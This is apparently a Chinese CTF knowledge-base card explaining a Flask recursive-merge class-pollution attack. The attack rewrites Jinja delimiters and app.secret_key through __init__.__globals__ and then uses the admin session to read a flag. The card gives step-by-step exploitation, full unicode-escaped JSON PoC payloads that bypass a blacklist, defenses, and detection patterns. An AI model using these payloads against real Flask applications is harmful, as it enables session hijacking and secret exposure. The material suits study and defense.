---
id: web-python-flask-merge-pollution-jinja-delimiter-secret-key
title: 'Flask merge 原型链污染改写 jinja_env 定界符与 secret_key：flag 模板用 [# #] 时伪造会话读 flag'
type: scenario
domain: web
path: web/python
technique: flask-merge-pollution-jinja-delimiter-secret-key-session-forge
tags:
- python
- flask
- class-pollution
- prototype-pollution
- jinja2
- template-delimiter
- secret-key
- session-forgery
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1168
  verified_at: '2026-12-13T15:51:06+08:00'
  notes: 已对照原文全文与图片01-10核对：本卡对应图片03-04场景（flag.html为[#flag#]定界符，merge污染jinja_env定界符与secret_key后登录写session，访问/admin回显flag）；已修正卡内两处准确性问题：过滤器黑名单需将键名整体uXXXX转义而非仅转义下划线，PoC改为原文完整转义载荷；标题引号修复后经verify重新解析刷新索引。dedup与unicode黑名单卡为related、与pydash等卡为不同链，保留。图01/02与图05-10为已跳过场景（合并污染读proc环境变量、Jinja2编码绕过），跳过理由成立。原文未给受影响版本区间，affected_versions为空。未在本机复现。
url: /docs/web/python/web-python-flask-merge-pollution-jinja-delimiter-secret-key/
draft: false
kb_aliases:
- jinja_env 定界符污染
- variable_start_string 污染
- '[# #] 模板定界符'
- merge 污染 secret_key
- Flask 会话伪造读 flag
---

## 一句话结论

Flask 应用把用户 JSON 递归 `merge` 进对象时，可从 `__init__.__globals__['app']` 污染 `app.jinja_env.variable_start_string`/`variable_end_string` 与 `app.secret_key`：当目标 flag 模板使用 `[# #]` 这类自定义定界符（正常 `{{ }}` 不会渲染 `flag` 变量）时，先改定界符让 `[#flag#]` 生效，再改 secret_key 后用 `username=adminer&password=<新key>` 写入会话，访问受保护路由即可读出 flag。

## 原理

- **merge 污染的路径**：脆弱 merge 对每个 key 先 `hasattr(dst, k)`，为真且 value 是 dict 就 `getattr` 递归，于是 `__init__` → `__globals__` → `app` 一路可达 Flask 应用对象；`app.jinja_env` 是 Environment 实例，`app.secret_key` 是普通属性，最后 `setattr` 写入。
- **定界符为什么可改**：Jinja2 的 `Environment` 在编译模板时读取 `variable_start_string`/`variable_end_string`（默认 `{{`/`}}`）。flat 模板文件 `flag.html` 若写成 `[# flag #]`，用默认定界符渲染时整段是静态文本；把环境定界符改成 `[#`/`#]` 后再渲染，`flag` 变量才会被求值。
- **secret_key 与 session**：Flask 会话是客户端签名 cookie，`itsdangerous` 用 `app.secret_key` 签名。污染 `secret_key` 为已知值后，攻击者可用 `flask-unsign` 等工具按同样序列化格式自签 `{'username':'adminer','password':'<key>'}`，服务端校验通过。
- **两个污染必须按顺序**：定界符污染要在目标模板首次加载/编译前完成，否则模板缓存可能保留旧定界符；在同一进程内先发定界符 payload，再发 secret_key payload（或一个 payload 同时写两处）。
- **过滤器错位**：黑名单在 `json.loads` 之前对原始字节做子串匹配（`filter(str(request.data))`），关键词包括 `init`/`global`/`env`/`app`/`_`/`string`；因此要把键名整体写成 `\uXXXX` 转义（如 `\u005f\u005f\u0069\u006e\u0069\u0074\u005f\u005f` 表示 `__init__`），让请求原始文本中不出现任何关键词，而 `json.loads` 解析后仍是原键名。

## 触发条件

- 存在把用户 JSON 递归 merge/update 进对象的接口，入口对象能通过 `__init__.__globals__` 到达 `app`；
- 黑名单只匹配原始请求字节（可用 unicode 转义绕过）；
- flag 模板使用非默认定界符（需要污染 `variable_start_string`/`variable_end_string`）或另有受保护路由依赖 secret_key；
- Flask 进程单 worker 或同一 worker 处理后续请求（污染只影响当前进程）。

## 利用步骤

1. 读源码确认 merge 链、黑名单位置与 `/admin` 判定逻辑（示例要求 `username=="adminer"` 且 `password==app.secret_key`）。
2. 发送整串 `\uXXXX` 转义的 pollution payload 改定界符（见 PoC；直接写 `__init__`/`app`/`jinja_env` 会被黑名单拦截）。
3. 发送 payload 改 `app.secret_key` 为已知值（如 `Z3r4y`）。
4. 以 `username=adminer&password=Z3r4y` 正常登录，让服务端把字段写入 session；取响应 Set-Cookie。
5. 携带该 session 访问 `/admin`，`[#flag#]` 被渲染，返回 flag。

## PoC

黑名单过滤原始字节时，键名整体用 \uXXXX 转义（JSON 解析后等价于原键名，且原始文本中不出现 init/global/env/app/_/string 等关键词）：

```json
{
 "\u005f\u005f\u0069\u006e\u0069\u0074\u005f\u005f" : {
 "\u005f\u005f\u0067\u006c\u006f\u0062\u0061\u006c\u0073\u005f\u005f" : {
 "\u0061\u0070\u0070" : {
 "\u006a\u0069\u006e\u006a\u0061\u005f\u0065\u006e\u0076" :{"\u0076\u0061\u0072\u0069\u0061\u0062\u006c\u0065\u005f\u0073\u0074\u0061\u0072\u0074\u005f\u0073\u0074\u0072\u0069\u006e\u0067":"[#","\u0076\u0061\u0072\u0069\u0061\u0062\u006c\u0065\u005f\u0065\u006e\u0064\u005f\u0073\u0074\u0072\u0069\u006e\u0067":"#]"}
}
 }
 }
}
```
```json
{
 "\u005f\u005f\u0069\u006e\u0069\u0074\u005f\u005f" : {
 "\u005f\u005f\u0067\u006c\u006f\u0062\u0061\u006c\u0073\u005f\u005f" : {
 "\u0061\u0070\u0070" : {
 "\u0073\u0065\u0063\u0072\u0065\u0074\u005f\u006b\u0065\u0079" :"Z3r4y"
 }
 }
 }
}
```
随后 `POST username=adminer&password=Z3r4y` 取 session，`GET /admin` 读 flag。未在本机复现。

## 变体与关联

- 与 [[web-python-pydash-set-attribute-path-pollution]] 的 `__init__.__globals__.app.jinja_env.variable_start_string` 变体同 sink，但入口是递归 merge 且 PoC 为 JSON pollution 双请求；
- 与 [[web-python-recursive-merge-class-pollution-globals-rce]] 共用 merge→`__init__.__globals__` 入口，本条新增自定义定界符场景与会话伪造闭环；
- 定界符污染也可用 pydash.set_、属性污染等其他 primitives；secret_key 可被改后直接用 flask-unsign 伪造任意会话。

## 检测与防御

- 禁止把用户 JSON 递归 merge 进对象；使用 dataclass/白名单字段赋值。
- 对解析后的键做 dunder 白名单校验，而不是对原始字节做黑名单。
- secret_key 只从环境变量/密钥管理读取并在启动后不可变；模板引擎定界符固定，不随配置对象暴露给不可信数据。
- 检测：请求体出现 `_` 转义、`jinja_env`、`variable_start_string`、`secret_key`；同一会话短时间先改配置后访问 admin。
